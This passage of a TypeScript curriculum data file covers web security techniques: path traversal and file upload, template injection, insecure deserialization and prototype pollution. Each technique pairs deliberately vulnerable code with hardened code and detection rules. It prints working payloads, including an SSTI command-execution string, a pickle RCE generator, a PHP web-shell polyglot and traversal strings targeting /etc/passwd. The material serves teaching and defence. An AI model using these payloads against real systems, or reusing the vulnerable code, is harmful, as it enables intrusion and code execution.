import type { Technique } from "@/types/curriculum";

export const stage1bTechniques: Technique[] = [
  {
    id: 16,
    slug: "16-path-traversal-file-upload-hardening",
    stageId: 1,
    title: "Path Traversal & Insecure File Upload Hardening",
    type: "Both",
    difficulty: "Intermediate",
    summary:
      "Testing for directory traversal (../) or executable web-shell uploads, and preventing them via strict MIME/content checks, renamed files stored outside webroot, and malware scanning.",
    mentalModel:
      "Both path traversal and insecure file upload are trust-boundary failures between user-controlled metadata (filenames, archive entry paths, Content-Type headers) and the server filesystem or static web handler. When an application joins a user-supplied filename onto a base path or lets an HTTP server interpret uploaded bytes based on extension or magic bytes, untrusted data crosses into OS filesystem navigation or server-side code execution. Defense requires eliminating user-controlled path segments entirely (UUID-renamed storage outside webroot), canonicalizing paths before prefix checks, and validating actual file contents rather than client-supplied headers.",
    standards: [
      "OWASP Top 10:2025 A01 Broken Access Control",
      "OWASP ASVS 5.0 V5 File Handling",
      "CWE-22 Path Traversal",
      "CWE-434 Unrestricted Upload of Dangerous File Type",
    ],
    subtopics: [
      {
        title: "Path Canonicalization & Prefix Bypass Vectors",
        explanation:
          "Naive string filtering such as stripping '../' once fails against nested sequences ('....//'), double URL encoding ('%252e%252e%252f'), and mixed path separators on Windows. Real enforcement resolves the full canonical path on disk and asserts it begins with the canonical base directory plus a trailing separator.",
        keyMechanism:
          "Compare path.resolve() or fs.realpathSync() against baseDir + path.sep rather than substring matching raw input.",
      },
      {
        title: "Zip Slip & Archive Extraction Attacks",
        explanation:
          "When servers unpack uploaded ZIP, TAR, or DOCX archives, individual entry headers can carry relative traversal paths like '../../../../etc/cron.d/backdoor' or symlink entries pointing outside the extraction directory. Extraction libraries that join entry names blindly overwrite arbitrary system files.",
        keyMechanism:
          "Reject archive entries containing symlinks or resolved destinations outside the canonical extraction root before writing any byte.",
      },
      {
        title: "Content-Type Spoofing, Polyglots & Parser Confusion",
        explanation:
          "Client-supplied Content-Type headers and extensions can be forged trivially, while polyglot files combine valid image headers (e.g., GIF89a) with embedded PHP, JSP, or SVG JavaScript payloads. Even valid SVG or HTML uploads served inline under the application origin trigger stored XSS.",
        keyMechanism:
          "Inspect magic bytes, re-encode raster images (stripping metadata and polyglot trailers), serve downloads with Content-Disposition: attachment, and isolate uploads on a sandboxed domain.",
      },
      {
        title: "Out-of-Webroot Storage & Malware Scanning Pipeline",
        explanation:
          "Storing uploads inside a web-accessible directory exposes them to handler execution (e.g., .htaccess overrides, Apache multi-extension parsing like shell.php.jpg). Production systems rename files to random UUIDs, store them in object storage or outside webroot, and scan asynchronously in a quarantine bucket.",
        keyMechanism:
          "Generate opaque server-side storage keys, enforce strict size and decompression limits, and block public access until AV/CDR checks pass.",
      },
    ],
    practicalExample: {
      title: "Canonical Path Containment and Safe Image Re-Encoding in Node.js",
      scenario:
        "An invoice and avatar service allows users to upload profile pictures and download generated PDFs by filename, risking arbitrary file read via '../' and web-shell upload via polyglot files.",
      vulnerableOrAttack: {
        language: "typescript",
        filename: "upload-vulnerable.ts",
        code: `import fs from "node:fs";
import path from "node:path";

const UPLOAD_DIR = "/var/www/app/public/uploads";

export function saveAndServeVulnerable(
  originalName: string,
  mimeHeader: string,
  bytes: Buffer
) {
  // Vulnerable 1: trusts client MIME header and keeps original extension inside webroot
  if (!["image/png", "image/jpeg"].includes(mimeHeader)) {
    throw new Error("Invalid file type");
  }
  // Vulnerable 2: naive "../" strip defeated by "....//shell.php"
  const cleaned = originalName.replaceAll("../", "");
  const dest = path.join(UPLOAD_DIR, cleaned);
  fs.writeFileSync(dest, bytes);
  return { url: \`/uploads/\${cleaned}\` };
}

export function readInvoiceVulnerable(fileParam: string) {
  // Vulnerable 3: no canonical prefix check allows "../../etc/passwd"
  const target = path.join("/var/app/invoices", fileParam);
  return fs.readFileSync(target);
}`,
        annotation:
          "Relies on client Content-Type, single-pass '../' stripping, webroot storage, and unverified path joins.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "upload-hardened.ts",
        code: `import crypto from "node:crypto";
import fs from "node:fs";
import path from "node:path";
import sharp from "sharp";

const SAFE_VAULT = fs.realpathSync("/var/app/private-uploads");
const INVOICE_ROOT = fs.realpathSync("/var/app/invoices");

export async function saveAvatarHardened(bytes: Buffer) {
  if (bytes.length > 5 * 1024 * 1024) {
    throw new Error("Payload exceeds 5 MB limit");
  }
  // Verify actual image structure and re-encode to strip polyglot trailers and EXIF
  const cleanPng = await sharp(bytes, { limitInputPixels: 16_000_000 })
    .png({ compressionLevel: 9 })
    .toBuffer();

  const objectKey = \`\${crypto.randomUUID()}.png\`;
  const dest = path.join(SAFE_VAULT, objectKey);
  fs.writeFileSync(dest, cleanPng, { mode: 0o640 });
  return { objectKey };
}

export function readInvoiceHardened(fileParam: string): Buffer {
  if (!/^[a-zA-Z0-9_-]+\\.pdf$/.test(fileParam)) {
    throw new Error("Invalid filename format");
  }
  const resolved = path.resolve(INVOICE_ROOT, fileParam);
  const realTarget = fs.realpathSync(resolved);
  if (!realTarget.startsWith(INVOICE_ROOT + path.sep)) {
    throw new Error("Path traversal blocked");
  }
  return fs.readFileSync(realTarget);
}`,
        annotation:
          "Enforces pixel-bounded image re-encoding, UUID naming outside webroot, strict allowlist regex, and realpathSync prefix validation with trailing separator.",
      },
      walkthrough: [
        "saveAvatarHardened ignores original filenames and Content-Type headers, instead decoding and re-encoding the image through sharp with a pixel ceiling to neutralize polyglots and image bombs.",
        "The sanitized output is written under a fresh UUID filename inside /var/app/private-uploads outside the HTTP server webroot.",
        "readInvoiceHardened restricts input to an allowlisted PDF pattern, resolves symlinks via fs.realpathSync, and enforces a trailing path separator check so sibling directories like /var/app/invoices-backup cannot match.",
        "To verify, send `....//....//etc/passwd` and `%2e%2e%2f` variants to the invoice route. Both fail the regex with HTTP 400. Then plant a symlink inside `/var/app/invoices` that points to `/etc`. The realpath containment check rejects it even though the name passes the regex.",
      ],
    },
    caveats: [
      {
        title: "Prefix Check Without Trailing Separator",
        detail:
          "Checking resolvedPath.startsWith('/var/app/data') without adding path.sep allows access to sibling directory '/var/app/data-secrets/key.txt'. Always append path.sep before calling startsWith().",
      },
      {
        title: "SVG Uploads Are Active XML/HTML Payloads",
        detail:
          "Treating image/svg+xml as a safe raster image enables stored XSS because browsers execute inline <script> tags and onload handlers inside SVGs when opened directly.",
      },
      {
        title: "Multi-Stage Image Processing Bombs",
        detail:
          "Calling an image decoder without memory and pixel caps allows a 50 KB compressed PNG or TIFF to decompress into gigabytes of RAM (decompression bomb DoS).",
      },
    ],
    edgeCases: [
      {
        title: "Zip Slip via Symlink + Traversal Entry",
        scenario:
          "An attacker uploads a ZIP containing a symlink 'link -> /etc' followed by a file 'link/cron.d/pwn', bypassing naive entry-name checks that only inspect '..' strings.",
        mitigation:
          "Disable symlink creation during extraction, resolve every destination parent with realpath before writing, and verify containment inside the extraction root.",
      },
      {
        title: "Polyglot GIFAR / JPEG+PHP File",
        scenario:
          "An attacker prepends valid JPEG magic bytes (FF D8 FF E0) before '<?php system($_GET[0]); ?>' to pass file-signature validators like file-type or libmagic.",
        mitigation:
          "Fully re-encode images into a new canvas buffer with Pillow/sharp, store outside executable paths, and disable script execution in upload locations.",
      },
      {
        title: "Windows Trailing Dot and Alternate Data Streams",
        scenario:
          "On Windows, uploading `shell.asp.` or `shell.asp::$DATA` bypasses denylists that test whether the name ends in `.asp`. Win32 path normalization drops the trailing dot and `::$DATA` names the default NTFS stream, so the file lands on disk as `shell.asp` and IIS executes it.",
        mitigation:
          "Never use original filenames on disk; generate server-side UUIDs and enforce a strict extension allowlist.",
      },
    ],
    detection: [
      {
        source: "WAF / reverse proxy access logs",
        signal:
          "URI or query values on file, download, or export routes that contain `../`, `..\\`, `..%2f`, `%2e%2e`, `%252e`, `%c0%ae` or `%00`. Alert when one client sends more than 5 in a minute. False positive: internal DAST scanners and CMS editors that store relative links.",
      },
      {
        source: "Application logs",
        signal:
          "Rising count of `Path traversal blocked`, regex allowlist rejects, and `sharp` decode failures on the avatar route from one account or IP. Many decode failures in a row mean someone is testing polyglot or malformed images.",
      },
      {
        source: "Falco / Tetragon / EDR process telemetry",
        signal:
          "The web runtime (`node`, `php-fpm`, `w3wp.exe`) starts a shell, reads `/etc/passwd`, or writes files with `.php`, `.jsp`, `.aspx` or `.phtml` extensions under upload or webroot paths. Any hit is high severity.",
      },
      {
        source: "Malware scanner / object storage events",
        signal:
          "ClamAV or CDR quarantine verdicts, and uploads where the declared `Content-Type` does not match the detected magic bytes. Also alert if a quarantine bucket object becomes public before its scan finishes. That means the control is drifting.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Complete PortSwigger Web Security Academy Path Traversal and File Upload labs (including polyglot web shell and race-condition upload labs), then build an isolated archive extractor with Zip Slip unit tests.",
      tools: ["Burp Suite Community", "ffuf", "ExifTool", "Sharp / Pillow", "ClamAV (clamd Docker image)"],
      verificationSteps: [
        "Submit '../../etc/passwd', '....//....//etc/passwd', and '%252e%252e%252f' against the hardened download handler and confirm HTTP 400/403.",
        "Upload a JPEG+PHP polyglot and an SVG containing <script>alert(1)</script>; confirm raster re-encoding strips trailing PHP bytes and SVGs are rejected or served as attachment on an isolated origin.",
        "Test an archive containing '../escape.txt' and symlink entries against your extractor and verify zero files are created outside the target directory.",
        "Upload the EICAR test file to the quarantine bucket and confirm the ClamAV step blocks it. Confirm the object never becomes public and the scanner verdict shows up in logs.",
      ],
    },
    relatedIds: [5, 6, 7, 15, 23],
  },
  {
    id: 17,
    slug: "17-ssti-csti-template-injection",
    stageId: 1,
    title: "Server-Side & Client-Side Template Injection (SSTI / CSTI)",
    type: "Offensive",
    difficulty: "Intermediate",
    summary:
      "Injecting template syntax into server engines or client frameworks to escape sandboxes and execute arbitrary server code or browser scripts.",
    mentalModel:
      "Template engines compile dynamic strings containing placeholder syntax into executable code on the server (Jinja2, Twig, Freemarker, Pug) or inside the browser DOM (AngularJS, Vue, Handlebars). When developer code concatenates untrusted user input into the template string itself rather than passing it as a data context variable, the attacker controls template syntax and gains expression evaluation. In SSTI, traversing Python MROs or Java reflection gadgets escapes template sandboxes to achieve Remote Code Execution; in CSTI, client frameworks evaluate the expression inside the victim's DOM, yielding XSS even when HTML tags are escaped.",
    standards: [
      "OWASP Top 10:2025 A05 Injection",
      "OWASP ASVS 5.0 V1 Encoding and Sanitization",
      "CWE-1336 Improper Neutralization of Special Elements Used in a Template Engine",
      "CWE-94 Improper Control of Generation of Code",
    ],
    subtopics: [
      {
        title: "Polyglot Engine Fingerprinting",
        explanation:
          "Different template engines use distinct delimiters such as {{7*7}}, ${7*7}, #{7*7}, or <%= 7*7 %>. A structured probe sequence narrows down whether Jinja2, Twig, Mako, Freemarker, or ERB is running by observing arithmetic evaluation (49 vs '7777777') or syntax errors.",
        keyMechanism:
          "Probe with '${{<%[%\'\"}}%\\' and inspect error traces or arithmetic output ('7'*7 -> 7777777 in Jinja2 vs 49 in Twig).",
      },
      {
        title: "Python MRO & Sandbox Escape Gadgets",
        explanation:
          "In Python engines like Jinja2, even when globals like os or open are absent, attackers traverse built-in object graphs using __class__.__mro__ or __init__.__globals__ to reach subprocess.Popen or os.popen. SandboxedEnvironment restricts dunder attributes, yet exposed helper objects or format strings can re-open paths.",
        keyMechanism:
          "Walk ''.__class__.__mro__[1].__subclasses__() to locate a loaded class exposing __init__.__globals__['__builtins__'].",
      },
      {
        title: "Client-Side Template Injection (CSTI) Without Angle Brackets",
        explanation:
          "Applications that HTML-encode '<' and '>' safely prevent classic HTML XSS, yet if user text is rendered inside an ng-app, Vue mount point, or Handlebars template compiled client-side, payloads using only curly braces ({{constructor.constructor('alert(1)')()}}) execute JavaScript.",
        keyMechanism:
          "Server HTML escaping leaves '{{...}}' intact, which client-side template compilers subsequently evaluate as expressions.",
      },
      {
        title: "Safe Parameterized Rendering & Logic-Less Templates",
        explanation:
          "Never build template strings via f-strings, format(), or string concatenation; always load static template files and bind user values as named context arguments. For user-editable templates (e.g., email builders), run strictly logic-less engines like Mustache or isolated WebAssembly/Sandboxed environments.",
        keyMechanism:
          "Separate template compilation from untrusted data binding: render_template('msg.html', name=user_input).",
      },
    ],
    practicalExample: {
      title: "Jinja2 SSTI via Dynamic Error Greeting and Safe Context Binding",
      scenario:
        "A Flask microservice builds a custom 404 page or greeting banner by interpolating the user's query string directly into a Jinja2 template string.",
      vulnerableOrAttack: {
        language: "python",
        filename: "ssti_vulnerable.py",
        code: `from flask import Flask, request, render_template_string

app = Flask(__name__)

@app.get("/greet")
def greet():
    name = request.args.get("name", "guest")
    # Vulnerable: user input becomes part of the template source code
    template = f"<h1>Hello {name}!</h1>"
    return render_template_string(template)

# Attack payload (URL-encoded):
# /greet?name={{cycler.__init__.__globals__.os.popen('id').read()}}`,
        annotation:
          "Concatenating user input into render_template_string() compiles attacker expressions directly into Python bytecode.",
      },
      hardenedOrDefense: {
        language: "python",
        filename: "ssti_hardened.py",
        code: `from flask import Flask, request, render_template_string

app = Flask(__name__)

# Hardened: static template literal with autoescaping and bound context variable
GREET_TEMPLATE = "<h1>Hello {{ name }}!</h1>"

@app.get("/greet")
def greet():
    name = request.args.get("name", "guest")[:64]
    return render_template_string(GREET_TEMPLATE, name=name)`,
        annotation:
          "Passing name as a template variable prevents Jinja2 from parsing curly braces inside name and enables HTML autoescaping.",
      },
      walkthrough: [
        "In ssti_vulnerable.py, the f-string injects {{cycler.__init__.__globals__.os.popen('id').read()}} into the template string before Jinja2 parses it.",
        "Jinja2 evaluates cycler.__init__.__globals__, retrieves the os module reference, executes 'id', and renders command output inside <h1>.",
        "In ssti_hardened.py, GREET_TEMPLATE is a fixed constant string; {{ name }} performs a data lookup with autoescaping enabled, rendering attacker syntax as harmless literal text.",
        "Verify both versions with `curl 'http://localhost:5000/greet?name={{7*7}}'`. The vulnerable app returns `Hello 49!`. The hardened app returns `Hello {{7*7}}!`, which proves the input is data and not template code.",
      ],
    },
    caveats: [
      {
        title: "Jinja2 SandboxedEnvironment Is Not a Hard Security Boundary",
        detail:
          "Exposing custom objects, ORM models, or Flask request/config objects inside a SandboxedEnvironment often leaks reachable methods or attributes that bypass sandbox restrictions.",
      },
      {
        title: "PDF Generators and Email Engines Often Wrap SSTI",
        detail:
          "Server-side HTML-to-PDF renderers and marketing email template previews frequently compile user-edited HTML through Twig, Handlebars, or Jinja2, exposing internal files or cloud metadata.",
      },
      {
        title: "CSP Blocks Eval-Based CSTI Only Without unsafe-eval",
        detail:
          "Modern CSP without 'unsafe-eval' stops new Function() gadgets in client template compilers, whereas pre-compiled templates or gadgets using existing DOM sinks can still abuse CSTI.",
      },
    ],
    edgeCases: [
      {
        title: "Filter Bypass When Dots and Underscores Are Blocked",
        scenario:
          "A WAF or naive regex blocks '.' and '_' characters, stopping standard __class__.__mro__ payloads.",
        mitigation:
          "Do not rely on denylist filtering; attackers use Jinja2 attr() filter with hex escapes ('\\x5f\\x5fclass\\x5f\\x5f') or request.args lookups. Always bind input as context data.",
      },
      {
        title: "Vue 2 / AngularJS In-DOM Template Compilation CSTI",
        scenario:
          "A backend renders user-supplied text containing '{{_c.constructor(\"alert(1)\")()}}' into a DOM element controlled by Vue 2 or AngularJS.",
        mitigation:
          "Avoid mounting client-side template frameworks over server-rendered user content; use v-pre or escape/strip template delimiters only as secondary defense.",
      },
      {
        title: "FreeMarker `?new()` and Twig Filter Callbacks",
        scenario:
          "Outside Python, the escape gadget differs per engine. In FreeMarker, `<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}` instantiates a class that runs OS commands. In older Twig, filters such as `map` or `filter` accept a PHP callable name.",
        mitigation:
          "In FreeMarker set `new_builtin_class_resolver` to `TemplateClassResolver.ALLOWS_NOTHING_RESOLVER` and disable `?api`. Keep Twig on a current release and enable its `SecurityPolicy` sandbox for any user-editable template. The primary fix is still to never compile user input as template source.",
      },
    ],
    detection: [
      {
        source: "WAF / reverse proxy access logs",
        signal:
          "Parameters or JSON fields that contain `{{`, `${`, `<%=`, `#{` together with `__class__`, `__globals__`, `__subclasses__`, `?new()` or `freemarker.template.utility`. False positive: markdown, code snippets and i18n strings that use curly braces.",
      },
      {
        source: "Application error logs",
        signal:
          "`jinja2.exceptions.TemplateSyntaxError`, `UndefinedError`, FreeMarker `ParseException` or Twig `SyntaxError` raised on user-facing routes outside deploy windows. A polyglot probe such as `${{<%[%'\"}}%\\` reliably produces these errors.",
      },
      {
        source: "EDR / Falco process telemetry",
        signal:
          "A Python, Java or PHP web worker starts `sh`, `bash`, `id`, `whoami` or `curl`. Template engines never need child processes, so any hit is high severity.",
      },
      {
        source: "CSP violation reports (report-to endpoint)",
        signal:
          "`script-src` violations with `blockedURI: eval` from pages that mount AngularJS or Vue. This often means a CSTI payload tried to reach `Function()`. False positive: legacy widgets that still use `eval`.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Complete PortSwigger SSTI labs across Jinja2, Freemarker, ERB, and Tornado, plus CSTI labs in AngularJS/Vue.",
      tools: ["Burp Suite Repeater", "tplmap / SSTImap", "Python Flask"],
      verificationSteps: [
        "Send '${{<%[%\'\"}}%\\' to input fields that reflect data in pages, emails, or PDF exports and observe parser exceptions.",
        "Confirm arithmetic evaluation ('{{7*7}}' returning '49' or '7777777') indicates template code execution rather than literal reflection.",
        "Verify refactored endpoints pass static templates and render '{{7*7}}' literally as text in the HTTP response.",
        "Run `semgrep --config p/flask --config p/python` in CI and confirm zero findings for `render_template_string` or `jinja2.Template` built from f-strings, `format()` or concatenation.",
      ],
    },
    relatedIds: [5, 6, 7, 8, 19],
  },
  {
    id: 18,
    slug: "18-insecure-deserialization-signing",
    stageId: 1,
    title: "Insecure Deserialization Testing & Signature Verification",
    type: "Both",
    difficulty: "Advanced",
    summary:
      "Exploiting untrusted serialized objects (such as Java rO0 streams) to achieve remote code execution; mitigated by rejecting unsigned client serialization and preferring data-only formats.",
    mentalModel:
      "Native binary or object serialization formats (Java ObjectInputStream, Python pickle, PHP serialize, Ruby Marshal, .NET BinaryFormatter) encode both state and type instantiation instructions, automatically invoking lifecycle magic methods (readObject, __reduce__, __wakeup) during parsing before application logic ever inspects the result. Attackers chain existing classes on the application classpath ('gadget chains') to turn harmless object reconstruction into arbitrary method invocation or command execution. Safe architectures avoid native object deserialization on untrusted boundaries entirely, substituting strict data-only schemas (JSON/Protobuf) or verifying HMAC-SHA256 signatures before deserializing.",
    standards: [
      "OWASP Top 10:2025 A08 Software or Data Integrity Failures",
      "OWASP ASVS 5.0 V1.5 Safe Deserialization",
      "CWE-502 Deserialization of Untrusted Data",
    ],
    subtopics: [
      {
        title: "Serialization Magic Fingerprints & Gadget Chains",
        explanation:
          "Binary streams expose recognizable headers: Java serialized streams start with AC ED 00 05 ('rO0AB' in Base64), .NET BinaryFormatter often begins with 'AAEAAAD/////', and PHP uses 'O:<len>:\"ClassName\":...'. When parsed, gadget libraries like Apache Commons Collections or Spring Beans execute commands during readObject() or hashCode().",
        keyMechanism:
          "Magic methods (__reduce__, readObject, __destruct) trigger automatically during unmarshaling before type casting occurs.",
      },
      {
        title: "JSON Polymorphic Type Confusion",
        explanation:
          "Even JSON parsers become vulnerable to deserialization RCE when polymorphic type handling is enabled globally (e.g., Jackson enableDefaultTyping(), Newtonsoft.Json TypeNameHandling.All, Fastjson autoType). Attacker-controlled '@class' or '$type' fields instantiate dangerous gadget classes.",
        keyMechanism:
          "Disable global polymorphic typing and restrict type resolution to explicit @JsonSubTypes allowlists of DTO classes.",
      },
      {
        title: "HMAC Signature Verification Before Parsing",
        explanation:
          "If signed cookies or view-state tokens must carry structured state, verifying an HMAC-SHA256 tag over the exact serialized payload using constant-time comparison before calling any parser blocks tampering. Verification must precede deserialization, and signing keys must rotate without exposing legacy bypasses.",
        keyMechanism:
          "Verify HMAC(secret, payload) via hmac.compare_digest() prior to invoking the deserializer, or migrate to signed JSON.",
      },
      {
        title: "JEP 290 Look-Ahead ObjectInputFilter & Data-Only Formats",
        explanation:
          "Where legacy Java RPCs cannot immediately migrate to JSON or gRPC/Protobuf, JEP 290 ObjectInputFilter enforces strict class allowlists, depth limits, and array bounds before class instantiation. Long-term hardening eliminates native serialization altogether.",
        keyMechanism:
          "Use JSON with strict schema validation (Zod/Pydantic) or Protobuf; where forced to use ObjectInputStream, apply a deny-by-default ObjectInputFilter.",
      },
    ],
    practicalExample: {
      title: "Python Pickle RCE vs. HMAC-Signed JSON Session Validation",
      scenario:
        "A web application stores user preferences inside a Base64 cookie deserialized via Python's pickle module, allowing any user to forge a __reduce__ payload for RCE.",
      vulnerableOrAttack: {
        language: "python",
        filename: "deser_vulnerable.py",
        code: `import base64
import pickle

def load_prefs_vulnerable(cookie_b64: str) -> dict:
    raw = base64.b64decode(cookie_b64)
    # Vulnerable: pickle executes __reduce__ opcodes on untrusted bytes
    return pickle.loads(raw)

# Exploit generator (attacker side):
# class RCE:
#     def __reduce__(self):
#         import os
#         return (os.system, ("id",))
# payload = base64.b64encode(pickle.dumps(RCE())).decode()`,
        annotation:
          "pickle.loads() acts as a stack-based virtual machine that imports modules and invokes arbitrary callables during decoding.",
      },
      hardenedOrDefense: {
        language: "python",
        filename: "deser_hardened.py",
        code: `import base64
import hashlib
import hmac
import json
from pydantic import BaseModel, ConfigDict

SIGNING_KEY = b"replace-with-kms-managed-32byte-key"

class UserPrefs(BaseModel):
    model_config = ConfigDict(extra="forbid")
    theme: str
    items_per_page: int

def load_prefs_hardened(signed_cookie: str) -> UserPrefs:
    payload_b64, sig_hex = signed_cookie.split(".", 1)
    expected_sig = hmac.new(SIGNING_KEY, payload_b64.encode(), hashlib.sha256).hexdigest()
    if not hmac.compare_digest(sig_hex, expected_sig):
        raise ValueError("Invalid cookie signature")

    raw_json = base64.urlsafe_b64decode(payload_b64.encode()).decode("utf-8")
    data = json.loads(raw_json)
    return UserPrefs.model_validate(data)`,
        annotation:
          "Replaces pickle with data-only JSON, verifies HMAC-SHA256 with constant-time comparison before parsing, and validates fields against a strict Pydantic schema.",
      },
      walkthrough: [
        "In deser_vulnerable.py, pickle.loads() processes GLOBAL and REDUCE opcodes embedded by the attacker and immediately invokes os.system('id').",
        "In deser_hardened.py, hmac.compare_digest() verifies integrity over the Base64-encoded payload before any parsing occurs.",
        "Only after cryptographic authentication succeeds does json.loads() parse inert primitives, which UserPrefs.model_validate() validates against allowed types and extra='forbid'.",
        "Migration step: for one release, read old pickle cookies only to log and expire them (never call `pickle.loads`), issue new signed JSON cookies, then delete the legacy code path. Load `SIGNING_KEY` from KMS or a secret manager, not from source.",
      ],
    },
    caveats: [
      {
        title: "Signing Must Cover Algorithm and Key Version",
        detail:
          "Put a key ID in the signed envelope (for example `v1.<kid>.<payload>.<sig>`) so keys can rotate without downtime. Never accept unsigned payloads as a migration fallback. Never ship the signing key in a repo, container image or JS bundle. A leaked key lets anyone mint valid payloads, and if the format is still pickle that means RCE.",
      },
      {
        title: "YAML Safe Loading Pitfall",
        detail:
          "In PyYAML, yaml.load(data, Loader=yaml.FullLoader) or UnsafeLoader has historically had Python object-construction bypasses; always use yaml.safe_load().",
      },
      {
        title: "Look-Ahead Denylists Break on New Gadget Classes",
        detail:
          "Denylisting known gadget classes (like InvokerTransformer) repeatedly fails as researchers discover new JDK and library gadgets; only strict allowlists or data-only formats hold.",
      },
    ],
    edgeCases: [
      {
        title: "Gadget Chain Inside GZIP-Compressed Streams",
        scenario:
          "A WAF inspects requests for 'rO0AB' Base64 prefixes, but the endpoint auto-decompresses GZIP payloads ('H4sI...') hiding the Java serialization header.",
        mitigation:
          "Remove ObjectInputStream from HTTP endpoints entirely rather than relying on edge signature WAF rules.",
      },
      {
        title: "PHP PHAR Deserialization via File Functions",
        scenario:
          "Calling file_exists('phar://uploads/avatar.jpg') parses embedded serialized metadata in a PHAR polyglot archive and triggers POP chains even without unserialize().",
        mitigation:
          "Reject 'phar://' stream wrappers in file path validators and disallow PHAR execution in php.ini or stream wrapper unregistering.",
      },
      {
        title: "ASP.NET ViewState With a Leaked machineKey",
        scenario:
          "ViewState is MAC-protected, but if the `machineKey` leaks (a copied sample key, a `web.config` read through path traversal, or a key reused across apps), an attacker can sign a ysoserial.net `LosFormatter` gadget payload that the server deserializes.",
        mitigation:
          "Rotate any exposed `machineKey`, generate unique keys per app, and never use keys from documentation. Keep ViewState MAC on (it is forced on since .NET 4.5.2). Migrate off `BinaryFormatter`, which is obsolete and throws by default in .NET 9 and later.",
      },
    ],
    detection: [
      {
        source: "WAF / reverse proxy request inspection",
        signal:
          "Cookies, headers or bodies that contain serialization markers: `rO0AB` or hex `aced0005` (Java), `AAEAAAD/////` (.NET BinaryFormatter), `gASV` (Base64 pickle protocol 4), `O:<n>:\"` (PHP), or `H4sI` (gzip that may wrap them). False positive: legitimate Java RMI or legacy thick-client traffic, so baseline per endpoint.",
      },
      {
        source: "Application logs",
        signal:
          "Spikes in HMAC verification failures per client, Java `ObjectInputFilter` `REJECTED` events (enable `jdk.serialFilter` logging), `InvalidClassException`, and Jackson `InvalidTypeIdException`. Each one is a tampering attempt, not a user error.",
      },
      {
        source: "EDR / Falco process and DNS telemetry",
        signal:
          "A JVM, Python or PHP worker spawns `sh`, `cmd.exe` or `powershell`, or makes DNS lookups for random OAST domains. The ysoserial `URLDNS` probe causes exactly this lookup without running code.",
      },
      {
        source: "CI pipeline logs (SCA + Semgrep)",
        signal:
          "New findings for `pickle.loads`, `yaml.load`, `ObjectInputStream.readObject`, `enableDefaultTyping`, `TypeNameHandling.All`, or gadget-bearing libraries such as `commons-collections` 3.x. Fail the build on new sinks.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Exploit PortSwigger Insecure Deserialization labs (PHP POP chain, Java Apache Commons gadget, Ruby Marshal), then refactor a sample Python/Java endpoint to signed JSON.",
      tools: ["ysoserial", "phpggc", "Burp Suite Freddy", "Semgrep"],
      verificationSteps: [
        "Search codebase and HTTP traffic for 'rO0AB', 'pickle.loads', 'yaml.load', 'enableDefaultTyping', and 'unserialize('.",
        "Confirm modifying 1 byte in a signed JSON cookie triggers constant-time signature rejection before json.loads() runs.",
        "Run Semgrep deserialization ruleset across CI and confirm zero untrusted binary deserialization sinks remain.",
        "In a local lab container, send a harmless pickle payload that calls `os.system('touch /tmp/pwned')` to the vulnerable app and confirm the file appears. Send the same bytes to the hardened app and confirm it returns a signature error and no file is created.",
      ],
    },
    relatedIds: [16, 28, 81, 92, 115],
  },
  {
    id: 19,
    slug: "19-prototype-pollution",
    stageId: 1,
    title: "Prototype Pollution",
    type: "Offensive",
    difficulty: "Advanced",
    summary:
      "Injecting properties into JavaScript object prototypes (__proto__) on the client or server to escalate to DOM XSS, authorization bypass, or remote code execution.",
    mentalModel:
      "In JavaScript, objects inherit properties dynamically through their prototype chain (Object.prototype) unless created with a null prototype. When recursive merge, deep-clone, or query-string parsing functions copy attacker-controlled keys like '__proto__' or 'constructor.prototype' without filtering, they mutate the shared Object.prototype global singleton. Every other object in the runtime (authorization checks, template configs, child_process options) then inherits the polluted property when reading missing keys, turning a silent property injection into DOM XSS, privilege escalation, or RCE.",
    standards: [
      "OWASP Top 10:2025 A05 Injection",
      "OWASP ASVS 5.0 V15.3 Defensive Coding",
      "CWE-1321 Improperly Controlled Modification of Object Prototype Attributes",
    ],
    subtopics: [
      {
        title: "Client-Side Prototype Pollution to DOM XSS",
        explanation:
          "Query string or hash parsers (e.g., legacy jQuery deparam or custom URLSearchParams mappers) allow '?__proto__[transport_url]=data:,alert(1)'. Client libraries checking 'config.transport_url || defaultUrl' inherit the polluted value from Object.prototype and pass it to script.src or innerHTML sinks.",
        keyMechanism:
          "Pollute an optional config property on Object.prototype that a script/DOM gadget reads without Object.hasOwn() verification.",
      },
      {
        title: "Server-Side Prototype Pollution to RCE & Auth Bypass",
        explanation:
          "In Node.js Express/Fastify APIs, deep merging req.body into user or config objects lets attackers set '__proto__.isAdmin = true' or pollute Node internals like 'shell' and 'env.NODE_OPTIONS' read by child_process.spawn/fork, achieving full server RCE.",
        keyMechanism:
          "Node.js child_process options objects inspect optional properties such as 'shell', 'execArgv', and 'env' via standard property lookup.",
      },
      {
        title: "Alternative Vectors: constructor.prototype & JSON.parse",
        explanation:
          "Blocking only the literal string '__proto__' is bypassed via 'constructor.prototype.isAdmin'. Furthermore, while JSON.parse('{\"__proto__\":{\"a\":1}}') creates an own property named '__proto__' safely, passing that parsed object into a naive recursive merge function triggers Object.prototype mutation.",
        keyMechanism:
          "Sanitize or reject '__proto__', 'constructor', and 'prototype' keys in all recursive assignment, clone, and path-setter helpers.",
      },
      {
        title: "Structural Defenses: Map, Null Prototypes & Object.freeze",
        explanation:
          "Replacing dynamic plain-object dictionaries with JavaScript Map or Object.create(null) eliminates prototype chain inheritance for lookup tables. Validating JSON payloads with strict schemas (Zod) that strip unknown keys and freezing Object.prototype (or running Node with --disable-proto=throw) provides defense-in-depth.",
        keyMechanism:
          "Use Map / Object.create(null) for dynamic key-value stores, validate shapes with Zod, and use Object.hasOwn() before reading optional properties.",
      },
    ],
    practicalExample: {
      title: "Recursive Merge Prototype Pollution and Null-Prototype / Zod Hardening",
      scenario:
        "A Node.js preferences endpoint merges JSON request bodies into an in-memory settings object before spawning a report generator.",
      vulnerableOrAttack: {
        language: "javascript",
        filename: "merge-vulnerable.js",
        code: `function deepMergeVulnerable(target, source) {
  for (const key of Object.keys(source)) {
    if (source[key] && typeof source[key] === "object") {
      if (!target[key]) target[key] = {};
      // Vulnerable: when key === "__proto__" or "constructor", target[key] points to Object.prototype
      deepMergeVulnerable(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

// Attack JSON payload:
// {"__proto__": {"isAdmin": true}}
// Gadgets that read optional options objects (for example child_process "shell" or "env") can escalate this to RCE
